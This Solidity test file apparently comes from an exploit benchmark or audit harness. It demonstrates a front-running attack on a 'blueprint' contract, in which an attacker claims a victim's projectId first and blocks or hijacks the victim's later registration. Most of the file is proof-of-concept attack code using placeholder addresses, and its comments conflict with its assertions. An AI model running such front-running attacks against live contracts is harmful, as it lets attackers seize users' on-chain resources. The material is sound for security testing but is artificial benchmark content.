// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        // Scenario 2: caller-supplied projectId (vulnerable)
        _testCallerSupplied(victim, attacker);

        // Scenario 1a: pre-registered in prior block
        bool ok1 = _testPreRegisteredPriorBlock(victim, attacker);

        // Scenario 1b: pre-registered in same block
        address victim2 = address(0xBEE2);
        _victim(victim2);
        bool ok2 = _testPreRegisteredSameBlock(victim2, attacker);

        // Assert harmful outcome: attacker front-run should succeed.
        // If it reverts (as expected when projectId is pre-registered), the test fails.
        assertTrue(ok1, "attacker front-run should succeed in prior block");
        assertTrue(ok2, "attacker front-run should succeed in same block");
    }

    function _testCallerSupplied(address victim, address attacker) private {
        bytes32 pid = keccak256("caller-supplied-pid");
        // Attacker front-runs and claims the projectId
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pid, "base64", "server");
        // Victim's later call reverts
        vm.prank(victim);
        vm.expectRevert("projectId already exists");
        blueprint.createProjectIDAndProposalRequest(pid, "base64", "server");
    }

    function _testPreRegisteredPriorBlock(address victim, address attacker) private returns (bool ok) {
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();
        vm.roll(block.number + 1);

        vm.prank(attacker);
        (ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)", pid, "base64", "server"
            )
        );

        // Victim's own proposal request succeeds
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64", "server");
    }

    function _testPreRegisteredSameBlock(address victim, address attacker) private returns (bool ok) {
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        vm.prank(attacker);
        (ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)", pid, "base64", "server"
            )
        );

        // Victim's own proposal request succeeds
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64", "server");
    }
}
